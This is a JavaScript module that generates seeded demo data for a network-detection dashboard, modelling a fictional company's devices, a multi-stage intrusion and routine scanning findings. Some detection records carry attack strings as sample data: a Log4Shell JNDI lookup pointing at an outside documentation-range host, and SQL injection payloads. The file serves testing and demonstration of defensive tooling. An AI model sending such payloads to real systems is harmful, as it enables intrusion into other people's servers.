'use strict';
// Demo mode (DEMO=1): a fictional company network ("Acme Corp") so the app can be tried, tested and screenshotted
// without an ExtraHop appliance, a SentinelOne console or any API key. Nothing here touches the network.
//
// The data is built once at start-up from a fixed seed, with every time relative to "now", so each run looks the same
// and is always current. The shapes follow the RevealX REST API (detections, devices, formats, networks), the
// SentinelOne agent list and the threat intel sources, so the rest of the app runs unchanged on top of it.
//
// Every address and name is reserved for documentation: public IPs from 192.0.2.0/24, 198.51.100.0/24 and
// 203.0.113.0/24, domains under example.com / .net / .org, and MAC addresses with locally administered (made-up) OUIs.

const enabled = process.env.DEMO === '1';
const CONSOLE = 'https://revealx.example.com';
const NOW = Date.now();
const MIN = 60e3, HOUR = 3600e3, DAY = 86400e3;

// Small seeded PRNG (mulberry32): the same data on every start.
function rng(seed) {
  return () => {
    seed |= 0; seed = (seed + 0x6d2b79f5) | 0;
    let t = Math.imul(seed ^ (seed >>> 15), 1 | seed);
    t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t;
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const rand = rng(20261205);
const between = (a, b) => a + Math.floor(rand() * (b - a + 1));
const pick = list => list[Math.floor(rand() * list.length)];
const hex = n => Array.from({ length: n }, () => Math.floor(rand() * 16).toString(16)).join('');

// ---------- Devices ----------
const OUI = { Dell: '0a:d3:11', Lenovo: '0a:4c:52', HP: '0e:21:5a', Apple: '06:a1:c4', Cisco: '02:1c:58', Brother: '02:80:77', Poly: '02:04:f2', Axis: '0e:8c:2d', Fortinet: '02:09:0f', VMware: '0a:50:56', Synology: '06:11:32', Samsung: '0e:5f:9b' };
const mac = vendor => `${OUI[vendor]}:${hex(2)}:${hex(2)}:${hex(2)}`;

const DEVICES = [];
const byName = new Map();
let nextDeviceId = 1040;
function addDevice(name, ip, role, vendor, o = {}) {
  const id = nextDeviceId; nextDeviceId += between(1, 9);
  const host = /^(ACME|acme)-/.test(name) ? name.toLowerCase() : '';
  const d = {
    id, display_name: name, default_name: o.defaultName || name, custom_name: '',
    ipaddr4: ip, ipaddr6: '', macaddr: o.mac === null ? '' : o.mac || mac(vendor), vendor: o.vendorName || vendor,
    role, model: o.model || '', device_class: 'node',
    dns_name: o.dns ?? (host ? `${host}.acme.example.com` : ''), dhcp_name: o.dhcp ?? (role === 'pc' ? host : ''),
    netbios_name: o.netbios ?? (host && /^(pc|domain_controller|db_server|file_server|server)$/.test(role) ? name.toUpperCase() : ''),
    cdp_name: o.cdp || '', vlanid: o.vlan ?? 0, analysis: o.analysis || (o.critical || role !== 'pc' ? 'advanced' : 'standard'),
    critical: Boolean(o.critical), on_watchlist: Boolean(o.watchlist), is_l3: true,
    cloud_instance_name: '', vpc_id: '', subnet_id: '',
    discover_time: NOW - (o.discoveredDays ?? between(40, 700)) * DAY - between(0, 23) * HOUR,
    last_seen_time: NOW - (o.lastSeen ?? between(1, 90) * MIN),
    description: o.description || '', node_id: null, discovery_id: hex(16),
  };
  d.mod_time = d.last_seen_time;
  DEVICES.push(d);
  byName.set(name, d);
  return d;
}

// Servers (VLAN 20), DMZ (VLAN 30), network gear.
addDevice('ACME-SRV-DC01', '10.20.0.10', 'domain_controller', 'VMware', { critical: true, vlan: 20, model: 'Virtual machine', description: 'Primary domain controller, DNS' });
addDevice('ACME-SRV-DC02', '10.20.0.11', 'domain_controller', 'VMware', { critical: true, vlan: 20, model: 'Virtual machine', description: 'Secondary domain controller, DNS' });
addDevice('ACME-SRV-DB01', '10.20.0.21', 'db_server', 'Dell', { critical: true, watchlist: true, vlan: 20, model: 'PowerEdge R750', description: 'ERP database (SQL Server)' });
addDevice('ACME-SRV-DB02', '10.20.0.22', 'db_server', 'Dell', { vlan: 20, model: 'PowerEdge R650', description: 'Reporting database' });
addDevice('ACME-SRV-FS01', '10.20.0.31', 'file_server', 'Dell', { critical: true, vlan: 20, model: 'PowerEdge R550', description: 'Department file shares' });
addDevice('ACME-SRV-APP01', '10.20.0.41', 'server', 'VMware', { vlan: 20, model: 'Virtual machine', description: 'Intranet application server' });
addDevice('ACME-SRV-APP02', '10.20.0.42', 'server', 'VMware', { vlan: 20, model: 'Virtual machine', description: 'Build server' });
addDevice('ACME-SRV-BKP01', '10.20.0.51', 'server', 'Dell', { vlan: 20, model: 'PowerEdge R740xd', description: 'Backup server' });
addDevice('ACME-SRV-MAIL01', '10.20.0.61', 'server', 'VMware', { vlan: 20, model: 'Virtual machine', description: 'Mail relay' });
addDevice('ACME-SRV-VULN01', '10.20.0.71', 'server', 'VMware', { vlan: 20, model: 'Virtual machine', description: 'Vulnerability scanner (weekly scans)' });
addDevice('ACME-SRV-SCCM01', '10.20.0.81', 'server', 'VMware', { vlan: 20, model: 'Virtual machine', description: 'Endpoint management' });
addDevice('ACME-SRV-WEB01', '10.30.0.15', 'http_server', 'VMware', { critical: true, vlan: 30, model: 'Virtual machine', description: 'Customer portal (DMZ)' });
addDevice('ACME-SRV-WEB02', '10.30.0.16', 'http_server', 'VMware', { vlan: 30, model: 'Virtual machine', description: 'Marketing site (DMZ)' });
addDevice('nas-01', '10.20.0.90', 'file_server', 'Synology', { vlan: 20, model: 'RS2423+', dns: 'nas-01.acme.example.com' });
addDevice('fw-edge-01', '10.0.0.1', 'firewall', 'Fortinet', { critical: true, vlan: 1, model: 'FortiGate 200F', dns: 'fw-edge-01.acme.example.com' });
addDevice('core-sw-01', '10.0.0.2', 'gateway', 'Cisco', { vlan: 1, model: 'Catalyst 9300', cdp: 'core-sw-01', dns: 'core-sw-01.acme.example.com' });
addDevice('vpn-gw-01', '10.0.0.5', 'vpn_gateway', 'Fortinet', { vlan: 1, model: 'FortiGate 100F', dns: 'vpn.acme.example.com' });
addDevice('lb-dmz-01', '10.30.0.5', 'load_balancer', 'VMware', { vlan: 30, model: 'Virtual appliance' });

// Laptops and workstations (VLAN 40 / 41).
const LAPTOPS = [101, 103, 104, 106, 107, 109, 110, 112, 113, 115, 117, 118, 119, 121, 122, 124, 125, 127, 128, 130, 131, 133, 134, 136, 137, 139, 140, 142, 143, 145, 146, 148, 149, 151, 152, 154, 155, 157, 158];
for (const n of LAPTOPS) {
  const vendor = n % 3 === 0 ? 'Lenovo' : n % 3 === 1 ? 'Dell' : 'HP';
  const model = { Lenovo: 'ThinkPad T14 Gen 4', Dell: 'Latitude 7440', HP: 'EliteBook 840 G10' }[vendor];
  addDevice(`ACME-LT-0${n}`, `10.40.${n < 130 ? 1 : 2}.${n}`, 'pc', vendor, { vlan: 40, model, lastSeen: between(2, 300) * MIN });
}
for (let n = 201; n <= 214; n++) addDevice(`ACME-WS-0${n}`, `10.41.0.${n - 150}`, 'pc', n % 2 ? 'Dell' : 'HP', { vlan: 41, model: n % 2 ? 'OptiPlex 7010' : 'EliteDesk 800 G9' });

// Printers, phones, cameras, mobiles, VPN clients.
for (const [name, ip, v] of [['printer-2f', '10.50.0.21', 'Brother'], ['printer-3f', '10.50.0.31', 'HP'], ['printer-5f', '10.50.0.51', 'Brother'], ['printer-lobby', '10.50.0.11', 'HP']]) {
  addDevice(name, ip, 'printer', v, { vlan: 50, model: v === 'HP' ? 'LaserJet M611' : 'MFC-L8900', dns: `${name}.acme.example.com`, analysis: 'discovery' });
}
for (let n = 1021; n <= 1032; n++) addDevice(`voip-${n}`, `10.51.0.${n - 1000}`, 'voip_phone', 'Poly', { vlan: 51, model: 'VVX 450', dns: '', analysis: 'discovery' });
for (const [name, ip] of [['cam-lobby-01', '10.52.0.11'], ['cam-dock-02', '10.52.0.12'], ['cam-parking-03', '10.52.0.13']]) addDevice(name, ip, 'other', 'Axis', { vlan: 52, model: 'P3268-LVE', dns: '', analysis: 'discovery' });
for (const [i, v] of ['Apple', 'Samsung', 'Apple', 'Apple', 'Samsung'].entries()) {
  addDevice(`Device ${OUI[v].replace(/:/g, '')}${hex(6)}`, `10.45.0.${60 + i * 7}`, 'mobile_device', v, { vlan: 45, dns: '', dhcp: '', netbios: '', analysis: 'discovery' });
}
for (const ip of ['10.60.0.23', '10.60.0.31', '10.60.0.44']) addDevice(`VPN Client ${ip}`, ip, 'vpn_client', 'Fortinet', { vlan: 60, mac: null, vendorName: '', dns: '', dhcp: '', netbios: '', analysis: 'discovery' });
// Seen earlier in the month, not this week (the 30-day device view shows them).
byName.get('ACME-LT-0154').last_seen_time = NOW - 11 * DAY;
byName.get('ACME-WS-0213').last_seen_time = NOW - 19 * DAY;
for (const d of DEVICES) d.mod_time = d.last_seen_time;

const dev = n => byName.get(n);

// ---------- Detection types ----------
const TA = {
  recon: ['TA0043', 'Reconnaissance'], initial: ['TA0001', 'Initial Access'], exec: ['TA0002', 'Execution'], cred: ['TA0006', 'Credential Access'],
  discovery: ['TA0007', 'Discovery'], lateral: ['TA0008', 'Lateral Movement'], collection: ['TA0009', 'Collection'], c2: ['TA0011', 'Command and Control'],
  exfil: ['TA0010', 'Exfiltration'], impact: ['TA0040', 'Impact'],
};
const T = (id, name) => ({ id, name });
const TYPES = {
  beaconing: { name: 'Beaconing to rare domain', cats: ['sec', 'sec.attack', 'sec.command'], tactics: [TA.c2], techs: [T('T1071.001', 'Web Protocols'), T('T1573', 'Encrypted Channel')], risk: [78, 90] },
  dns_tunnel: { name: 'DNS tunnel', cats: ['sec', 'sec.attack', 'sec.command', 'sec.exfil'], tactics: [TA.c2, TA.exfil], techs: [T('T1071.004', 'DNS'), T('T1048', 'Exfiltration Over Alternative Protocol')], risk: [72, 84] },
  port_scan: { name: 'Port scan', cats: ['sec', 'sec.attack', 'sec.recon'], tactics: [TA.discovery], techs: [T('T1046', 'Network Service Discovery')], risk: [45, 66] },
  ldap_enum: { name: 'LDAP enumeration', cats: ['sec', 'sec.attack', 'sec.recon'], tactics: [TA.discovery], techs: [T('T1087.002', 'Domain Account'), T('T1069.002', 'Domain Groups')], risk: [52, 64] },
  smb_brute_force: { name: 'SMB brute force', cats: ['sec', 'sec.attack', 'sec.lateral'], tactics: [TA.cred, TA.lateral], techs: [T('T1110.001', 'Password Guessing'), T('T1021.002', 'SMB/Windows Admin Shares')], risk: [68, 78] },
  remote_exec: { name: 'Remote service execution (PsExec)', cats: ['sec', 'sec.attack', 'sec.lateral'], tactics: [TA.lateral, TA.exec], techs: [T('T1569.002', 'Service Execution'), T('T1021.002', 'SMB/Windows Admin Shares')], risk: [82, 89] },
  kerberoasting: { name: 'Kerberoasting', cats: ['sec', 'sec.attack', 'sec.lateral'], tactics: [TA.cred], techs: [T('T1558.003', 'Kerberoasting')], risk: [80, 86] },
  dcsync: { name: 'DCSync replication request', cats: ['sec', 'sec.attack', 'sec.action'], tactics: [TA.cred], techs: [T('T1003.006', 'DCSync')], risk: [90, 96] },
  data_staging: { name: 'Data staging', cats: ['sec', 'sec.attack', 'sec.action'], tactics: [TA.collection], techs: [T('T1074.002', 'Remote Data Staging'), T('T1039', 'Data from Network Shared Drive')], risk: [78, 84] },
  data_exfil: { name: 'Unusual outbound data transfer', cats: ['sec', 'sec.attack', 'sec.exfil'], tactics: [TA.exfil], techs: [T('T1048.002', 'Exfiltration Over Asymmetric Encrypted Non-C2 Protocol')], risk: [90, 97] },
  inbound_scan: { name: 'Inbound port scan', cats: ['sec', 'sec.attack', 'sec.recon'], tactics: [TA.recon], techs: [T('T1595.001', 'Scanning IP Blocks')], risk: [22, 42] },
  web_scan: { name: 'Web directory scan', cats: ['sec', 'sec.attack', 'sec.recon'], tactics: [TA.recon], techs: [T('T1595.003', 'Wordlist Scanning')], risk: [30, 48] },
  log4shell: { name: 'Log4Shell exploit attempt (CVE-2021-44228)', cats: ['sec', 'sec.attack', 'sec.exploit'], tactics: [TA.initial], techs: [T('T1190', 'Exploit Public-Facing Application')], risk: [70, 82] },
  sql_injection: { name: 'SQL injection attempt', cats: ['sec', 'sec.attack', 'sec.exploit'], tactics: [TA.initial], techs: [T('T1190', 'Exploit Public-Facing Application')], risk: [58, 74] },
  rdp_brute_force: { name: 'RDP brute force', cats: ['sec', 'sec.attack', 'sec.exploit'], tactics: [TA.cred], techs: [T('T1110.001', 'Password Guessing'), T('T1133', 'External Remote Services')], risk: [55, 70] },
  crypto_mining: { name: 'Cryptocurrency mining pool connection', cats: ['sec', 'sec.botnet', 'sec.command'], tactics: [TA.impact], techs: [T('T1496', 'Resource Hijacking')], risk: [62, 70] },
  cleartext_ldap: { name: 'Cleartext LDAP authentication', cats: ['sec', 'sec.hardening'], tactics: [TA.cred], techs: [T('T1040', 'Network Sniffing')], risk: [30, 38] },
  smbv1: { name: 'SMBv1 in use', cats: ['sec', 'sec.hardening'], tactics: [], techs: [], risk: [35, 42] },
  weak_tls: { name: 'Weak TLS cipher suite', cats: ['sec', 'sec.hardening'], tactics: [], techs: [], risk: [22, 30] },
  expired_cert: { name: 'Expired server certificate', cats: ['sec', 'sec.caution'], tactics: [], techs: [], risk: [12, 20] },
  rare_ssh: { name: 'Rare SSH connection', cats: ['sec', 'sec.caution'], tactics: [TA.lateral], techs: [T('T1021.004', 'SSH')], risk: [38, 48] },
  smb_rename: { name: 'Mass file renames over SMB', cats: ['sec', 'sec.attack', 'sec.action'], tactics: [TA.impact], techs: [T('T1486', 'Data Encrypted for Impact')], risk: [80, 86] },
  dns_errors: { name: 'DNS server errors', cats: ['perf', 'perf.network'], tactics: [], techs: [], risk: [null, null] },
  db_slow: { name: 'Slow database transactions', cats: ['perf', 'perf.db'], tactics: [], techs: [], risk: [null, null] },
  http_errors: { name: 'HTTP server errors', cats: ['perf', 'perf.web'], tactics: [], techs: [], risk: [null, null] },
  tcp_retrans: { name: 'High TCP retransmissions', cats: ['perf', 'perf.network'], tactics: [], techs: [], risk: [null, null] },
};

// ---------- Participants ----------
const asDev = (name, role, extra = {}) => { const d = dev(name); return { role, object_type: 'device', object_id: d.id, hostname: d.dns_name || '', external: false, ...extra }; };
let ipObj = 900000;
const asIp = (ip, role, hostname = '', extra = {}) => ({ role, object_type: 'ipaddr', object_id: ipObj++, object_value: ip, hostname, external: !/^10\./.test(ip), ...extra });
const bold = n => `**${n}**`;

// ---------- Detections ----------
const DETECTIONS = [];
const ASSIGNEES = ['jdoe', 'asmith', 'kpatel'];
let ticket = 20400;

function addDetection(type, start, parts, o = {}) {
  const t = TYPES[type];
  const risk = o.risk ?? (t.risk[0] == null ? null : between(t.risk[0], t.risk[1]));
  const age = NOW - start;
  // Older detections are mostly closed; this week's are still being worked.
  const status = o.status !== undefined ? o.status
    : t.cats[0] === 'perf' ? (age > 2 * DAY ? 'closed' : 'new')
    : age > 6 * DAY ? (rand() < 0.88 ? 'closed' : 'acknowledged')
      : age > 2 * DAY ? pick(['acknowledged', 'in_progress', 'closed', 'new'])
        : pick(['new', 'new', 'in_progress']);
  const update = Math.max(start + 2 * MIN, Math.min(NOW - between(1, 40) * MIN, start + (o.duration ?? between(5, 240) * MIN)));
  const d = {
    id: 0, type, title: o.title || t.name, description: o.description || '', risk_score: risk, categories: t.cats,
    status,
    resolution: status === 'closed' ? o.resolution || pick(['action_taken', 'no_action_taken', 'no_action_taken']) : '',
    assignee: status && status !== 'new' ? o.assignee || pick(ASSIGNEES) : '',
    ticket_id: o.ticket || (status && status !== 'new' && risk >= 60 ? `INC-${ticket++}` : ''),
    start_time: start, end_time: update, update_time: update, mod_time: update,
    mitre_tactics: t.tactics.map(([id, name]) => ({ id, name })), mitre_techniques: t.techs,
    participants: parts, properties: o.properties || {}, is_user_created: false, recommended: (risk || 0) >= 80,
  };
  DETECTIONS.push(d);
  return d;
}

// The incident this demo is built around: a phished laptop (ACME-LT-0142) that beacons out, explores the network,
// moves to the ERP database and ships an archive to an outside host. Three days, newest at the end.
const C2_IP = '203.0.113.77', C2_DOMAIN = 'cdn-update.example.net', DROP_IP = '198.51.100.23', DROP_DOMAIN = 'files.example.org';
const t0 = NOW - 66 * HOUR;
addDetection('beaconing', t0, [asIp(C2_IP, 'offender', C2_DOMAIN), asDev('ACME-LT-0142', 'victim')], {
  status: 'in_progress', assignee: 'jdoe', ticket: 'INC-20431', risk: 88, duration: 62 * HOUR,
  description: `${bold('ACME-LT-0142')} made HTTPS connections to ${bold(C2_DOMAIN)} (${C2_IP}) at a near-constant interval of about 5 minutes. No other device on the network has contacted this domain in the last 30 days, and the TLS fingerprint does not match the browsers seen on this host.\n\nRegular check-ins to a rare destination are typical of command-and-control implants.`,
  properties: { domain: C2_DOMAIN, server_ip: C2_IP, interval_seconds: 300, connections: 1186, ja3_hash: '6f4a1c9e2b7d3f0a8e5c1b9d7a3e2f40', first_contact: new Date(t0).toISOString() },
});
addDetection('ldap_enum', t0 + 5.5 * HOUR, [asDev('ACME-LT-0142', 'offender', { username: 'ACME\\sales.temp07' }), asDev('ACME-SRV-DC01', 'victim')], {
  status: 'acknowledged', assignee: 'jdoe', ticket: 'INC-20431', risk: 61,
  description: `${bold('ACME-LT-0142')} sent 2,412 LDAP queries to ${bold('ACME-SRV-DC01')} in 9 minutes, reading every user, group and computer object including the members of Domain Admins. Workstations rarely enumerate the directory like this; tools such as BloodHound and ADFind do.`,
  properties: { queries: 2412, filters: ['(objectClass=user)', '(objectClass=group)', '(adminCount=1)', '(servicePrincipalName=*)'], account: 'ACME\\sales.temp07' },
});
addDetection('port_scan', t0 + 6.2 * HOUR, [asDev('ACME-LT-0142', 'offender'), ...['ACME-SRV-FS01', 'ACME-SRV-DB01', 'ACME-SRV-DB02', 'ACME-SRV-APP01', 'ACME-SRV-BKP01', 'nas-01'].map(n => asDev(n, 'victim'))], {
  status: 'acknowledged', assignee: 'jdoe', ticket: 'INC-20431', risk: 64,
  description: `${bold('ACME-LT-0142')} probed 254 hosts in 10.20.0.0/24 on ports 22, 135, 139, 445, 1433, 3389 and 5985 within 4 minutes. ACME-LT-0142 is not an approved scanner.`,
  properties: { ports: [22, 135, 139, 445, 1433, 3389, 5985], hosts_probed: 254, subnet: '10.20.0.0/24' },
});
addDetection('smb_brute_force', t0 + 19 * HOUR, [asDev('ACME-LT-0142', 'offender'), asDev('ACME-SRV-FS01', 'victim', { username: 'svc_backup' })], {
  status: 'in_progress', assignee: 'jdoe', ticket: 'INC-20431', risk: 76,
  description: `${bold('ACME-SRV-FS01')} rejected 318 SMB logins from ${bold('ACME-LT-0142')} for 41 different accounts, followed by a successful login as **svc_backup**. A burst of failures that ends in a success is a strong sign of password guessing.`,
  properties: { failed_logins: 318, accounts_tried: 41, successful_account: 'svc_backup', protocol: 'SMB2' },
});
addDetection('kerberoasting', t0 + 21 * HOUR, [asDev('ACME-LT-0142', 'offender', { username: 'ACME\\sales.temp07' }), asDev('ACME-SRV-DC01', 'victim')], {
  status: 'in_progress', assignee: 'asmith', ticket: 'INC-20431', risk: 84,
  description: `${bold('ACME-LT-0142')} requested Kerberos service tickets for 14 service accounts in under a minute, all with RC4 encryption. Service tickets encrypted with RC4 can be cracked offline to recover the service account password.`,
  properties: { service_principals: 14, encryption: 'RC4-HMAC', examples: ['MSSQLSvc/acme-srv-db01.acme.example.com:1433', 'HTTP/acme-srv-app01.acme.example.com', 'CIFS/acme-srv-bkp01.acme.example.com'] },
});
addDetection('remote_exec', t0 + 29 * HOUR, [asDev('ACME-LT-0142', 'offender', { username: 'svc_backup' }), asDev('ACME-SRV-DB01', 'victim')], {
  status: 'new', risk: 87,
  description: `${bold('ACME-LT-0142')} copied an executable to the ADMIN$ share on ${bold('ACME-SRV-DB01')} and created a service to run it, the pattern used by PsExec and similar tools. The account used, **svc_backup**, has never logged on to ACME-SRV-DB01 from a workstation before.`,
  properties: { share: '\\\\ACME-SRV-DB01\\ADMIN$', file: 'PSEXESVC.exe', service: 'PSEXESVC', account: 'svc_backup', sha256: '3f2a9c71d4e8b05a6c1f7e92d3b84a0c5e6f1d2a8b9c7e40f1a2d3c4b5e6f789' },
});
addDetection('dcsync', t0 + 38 * HOUR, [asDev('ACME-LT-0142', 'offender', { username: 'svc_backup' }), asDev('ACME-SRV-DC02', 'victim')], {
  status: 'new', risk: 94,
  description: `${bold('ACME-LT-0142')} asked ${bold('ACME-SRV-DC02')} to replicate directory data (DRSUAPI GetNCChanges), a request only domain controllers normally make. This is how DCSync attacks pull password hashes, including the krbtgt account, without touching the domain controller itself.`,
  properties: { operation: 'DRSGetNCChanges', account: 'svc_backup', objects_requested: 'krbtgt, Administrator' },
});
addDetection('data_staging', t0 + 50 * HOUR, [asDev('ACME-SRV-DB01', 'offender'), asDev('ACME-SRV-FS01', 'victim')], {
  status: 'new', risk: 82, duration: 95 * MIN,
  description: `${bold('ACME-SRV-DB01')} read 4.1 GB from the Finance and HR shares on ${bold('ACME-SRV-FS01')} in 95 minutes and wrote a single 3.6 GB archive (erp_export.7z) to a temporary folder. The database server does not normally read these shares.`,
  properties: { bytes_read: '4.1 GB', files_read: 18240, shares: ['\\\\ACME-SRV-FS01\\Finance', '\\\\ACME-SRV-FS01\\HR'], archive: 'C:\\Windows\\Temp\\erp_export.7z' },
});
addDetection('data_exfil', t0 + 58 * HOUR, [asDev('ACME-SRV-DB01', 'offender'), asIp(DROP_IP, 'victim', DROP_DOMAIN)], {
  status: 'new', risk: 96, duration: 3 * HOUR,
  description: `${bold('ACME-SRV-DB01')} uploaded 3.7 GB over HTTPS to ${bold(DROP_DOMAIN)} (${DROP_IP}) in three hours. The server's normal outbound traffic is under 50 MB a day and limited to update services. Upload size and timing match the archive staged earlier.`,
  properties: { bytes_out: '3.7 GB', destination: DROP_DOMAIN, destination_ip: DROP_IP, protocol: 'HTTPS', baseline_daily_out: '46 MB' },
});

// A second, unrelated thread: DNS tunnelling from another laptop, three days in a row.
for (const [i, h] of [[0, 110], [1, 86], [2, 31]]) {
  addDetection('dns_tunnel', NOW - h * HOUR, [asDev('ACME-LT-0117', 'offender'), asIp('192.0.2.53', 'victim', 't.example.org')], {
    status: i < 2 ? 'acknowledged' : 'new', risk: [73, 77, 81][i], assignee: 'kpatel', ticket: i < 2 ? 'INC-20428' : '',
    description: `${bold('ACME-LT-0117')} sent ${['6,904', '9,118', '12,560'][i]} DNS TXT queries for long, random-looking subdomains of ${bold('t.example.org')}. The names carry about 180 bytes of encoded data each, far more than normal lookups. Data may be leaving the network inside DNS.`,
    properties: { domain: 't.example.org', queries: [6904, 9118, 12560][i], record_type: 'TXT', avg_label_length: 58, resolver: '10.20.0.10' },
  });
}
// A workstation talking to a mining pool.
addDetection('crypto_mining', NOW - 41 * HOUR, [asIp('198.51.100.140', 'offender', 'pool.example.net'), asDev('ACME-WS-0211', 'victim')], {
  status: 'acknowledged', assignee: 'asmith', ticket: 'INC-20429', risk: 67,
  description: `${bold('ACME-WS-0211')} keeps a Stratum connection open to ${bold('pool.example.net')} (198.51.100.140) on port 3333, the protocol mining software uses to receive work.`,
  properties: { protocol: 'Stratum', port: 3333, server: 'pool.example.net', server_ip: '198.51.100.140' },
});

// Background noise over 30 days: the internet knocking on the DMZ, the weekly scanner, hardening findings, perf issues.
const SCANNERS = ['192.0.2.14', '192.0.2.87', '192.0.2.201', '198.51.100.9', '198.51.100.66', '198.51.100.181', '203.0.113.5', '203.0.113.42', '203.0.113.118', '203.0.113.230'];
const WEB = ['ACME-SRV-WEB01', 'ACME-SRV-WEB02'];
const when = (daysAgo, earliestHour = 0.3) => NOW - daysAgo * DAY - (earliestHour + rand() * (23.5 - earliestHour)) * HOUR;
for (let day = 0; day < 30; day++) {
  for (let i = between(1, 3); i > 0; i--) {
    const ip = pick(SCANNERS);
    addDetection('inbound_scan', when(day), [asIp(ip, 'offender'), asDev(pick([...WEB, 'fw-edge-01', 'vpn-gw-01']), 'victim')], {
      description: `${bold(ip)} probed ${between(80, 1200)} ports on a public address of the network in ${between(2, 15)} minutes. Internet-wide scanning like this is routine; it is worth a look only if exploitation follows.`,
      properties: { scanner_ip: ip, ports_probed: between(80, 1200) },
    });
  }
  if (rand() < 0.45) {
    const ip = pick(SCANNERS);
    addDetection('web_scan', when(day), [asIp(ip, 'offender'), asDev(pick(WEB), 'victim')], {
      description: `${bold(ip)} requested ${between(900, 6000)} non-existent paths (/.env, /wp-admin/, /backup.zip, ...) in a short time: a wordlist scan for exposed files.`,
      properties: { requests: between(900, 6000), status_404: '97%', user_agent: 'Mozilla/5.0 (compatible; scanner)' },
    });
  }
  if (day % 4 === 1 || day === 0) {
    const ip = pick(SCANNERS);
    addDetection('log4shell', when(day), [asIp(ip, 'offender'), asDev('ACME-SRV-WEB01', 'victim')], {
      description: `An HTTP request from ${bold(ip)} to ${bold('ACME-SRV-WEB01')} carried a JNDI lookup string in the User-Agent header. ACME-SRV-WEB01 did not make an outbound LDAP connection afterwards, so the attempt most likely failed.`,
      properties: { payload: '${jndi:ldap://' + ip + ':1389/a}', header: 'User-Agent', cve: 'CVE-2021-44228', callback_seen: false },
    });
  }
  if (day % 3 === 2) {
    const ip = pick(SCANNERS);
    addDetection('sql_injection', when(day), [asIp(ip, 'offender'), asDev('ACME-SRV-WEB02', 'victim')], {
      description: `${bold(ip)} sent ${between(40, 300)} requests with SQL syntax (UNION SELECT, ' OR 1=1--) in query parameters to ${bold('ACME-SRV-WEB02')}.`,
      properties: { requests: between(40, 300), parameter: 'id', sample: "/products?id=1' UNION SELECT NULL,NULL--" },
    });
  }
  if (day % 5 === 3) {
    const ip = pick(SCANNERS);
    addDetection('rdp_brute_force', when(day), [asIp(ip, 'offender'), asDev('vpn-gw-01', 'victim')], {
      description: `${bold(ip)} made ${between(400, 2500)} failed login attempts against the remote access gateway.`,
      properties: { attempts: between(400, 2500), port: 3389 },
    });
  }
  if (day % 7 === 2) {
    // The weekly vulnerability scan (tuned as known noise, see TUNING below).
    addDetection('port_scan', when(day, 1), [asDev('ACME-SRV-VULN01', 'offender'), ...['ACME-SRV-DC01', 'ACME-SRV-FS01', 'ACME-SRV-APP01'].map(n => asDev(n, 'victim'))], {
      status: 'closed', resolution: 'no_action_taken', assignee: 'kpatel',
      description: `${bold('ACME-SRV-VULN01')} probed 1,024 ports on 312 internal hosts.`, properties: { hosts_probed: 312, ports: '1-1024' },
    });
  }
  if (day % 6 === 4) {
    const p = pick(['printer-2f', 'printer-3f', 'printer-5f']);
    addDetection('cleartext_ldap', when(day), [asDev(p, 'offender'), asDev('ACME-SRV-DC01', 'victim')], {
      description: `${bold(p)} authenticates to ${bold('ACME-SRV-DC01')} with an LDAP simple bind on port 389, sending the account password in clear text (scan-to-email address book).`,
      properties: { port: 389, bind: 'simple', account: 'svc_scan2mail' },
    });
  }
  if (day % 9 === 5) addDetection('smbv1', when(day), [asDev('printer-3f', 'offender'), asDev('ACME-SRV-FS01', 'victim')], {
    description: `${bold('printer-3f')} still negotiates SMB version 1 with ${bold('ACME-SRV-FS01')} for scan-to-folder.`, properties: { dialect: 'NT LM 0.12' } });
  if (day % 10 === 6) addDetection('weak_tls', when(day), [asDev('ACME-WS-0204', 'offender'), asDev('ACME-SRV-APP01', 'victim')], {
    description: `${bold('ACME-SRV-APP01')} accepted a TLS 1.0 session with a CBC cipher suite.`, properties: { version: 'TLS 1.0', cipher: 'TLS_RSA_WITH_AES_128_CBC_SHA' } });
  if (day === 12 || day === 4) addDetection('expired_cert', when(day), [asDev('ACME-SRV-WEB02', 'victim')], {
    description: `${bold('ACME-SRV-WEB02')} presented a certificate for www.example.com that expired 9 days earlier.`, properties: { subject: 'CN=www.example.com', expired: '9 days' } });
  if (day % 8 === 3) addDetection('rare_ssh', when(day), [asDev(pick(['ACME-WS-0203', 'ACME-LT-0121']), 'offender'), asDev('ACME-SRV-APP02', 'victim')], {
    description: `An SSH session from a workstation to ${bold('ACME-SRV-APP02')}, a connection not seen in the last 30 days.`, properties: { port: 22, bytes: '1.2 MB' } });
  if (day === 17) addDetection('smb_rename', when(day), [asDev('ACME-SRV-BKP01', 'offender'), asDev('ACME-SRV-FS01', 'victim')], {
    status: 'closed', resolution: 'no_action_taken', assignee: 'asmith', risk: 81,
    description: `${bold('ACME-SRV-BKP01')} renamed 22,410 files on ${bold('ACME-SRV-FS01')} in 20 minutes. Closed: the backup job's archive rotation, confirmed with the system owner.`, properties: { renames: 22410, extension: '.bak' } });
  for (let i = between(0, 2); i > 0; i--) {
    const [type, name] = pick([['dns_errors', 'ACME-SRV-DC02'], ['db_slow', 'ACME-SRV-DB02'], ['http_errors', 'ACME-SRV-WEB02'], ['tcp_retrans', 'core-sw-01']]);
    addDetection(type, when(day), [asDev(name, 'victim')], { description: `Performance: ${TYPES[type].name.toLowerCase()} on ${bold(name)} above the usual baseline.` });
  }
}
// A few low-risk laptop findings in the last week so the device list has some spread.
for (const [n, h] of [['ACME-LT-0109', 30], ['ACME-LT-0125', 52], ['ACME-LT-0136', 80], ['ACME-LT-0148', 130], ['ACME-WS-0208', 20]]) {
  addDetection('rare_ssh', NOW - h * HOUR, [asDev(n, 'offender'), asDev(pick(['ACME-SRV-APP02', 'ACME-SRV-APP01']), 'victim')], {
    description: `An SSH session from ${bold(n)}, a connection not seen in the last 30 days.`, properties: { port: 22 } });
}

// Ids in time order, newest highest, like RevealX.
DETECTIONS.sort((a, b) => a.start_time - b.start_time).forEach((d, i) => { d.id = 4218300 + i * 7 + (i % 5); });
const detById = new Map(DETECTIONS.map(d => [d.id, d]));
const FORMATS = Object.entries(TYPES).map(([type, t]) => ({ type, display_name: t.name }));
const APPLIANCE = 'a3f1c2d4-5e6f-4a7b-8c9d-0e1f2a3b4c5d';

// Local tuning rule for the weekly scanner (in memory only; nothing is written).
const TUNING = [{
  id: 'TDEMO1', type: 'port_scan', typeName: 'Port scan', offender: { kind: 'device', id: dev('ACME-SRV-VULN01').id, label: 'ACME-SRV-VULN01' }, victim: null,
  reason: 'Weekly authenticated vulnerability scan (change CHG-1182)', author: 'kpatel', created: new Date(NOW - 45 * DAY).toISOString(), expires: null,
}];

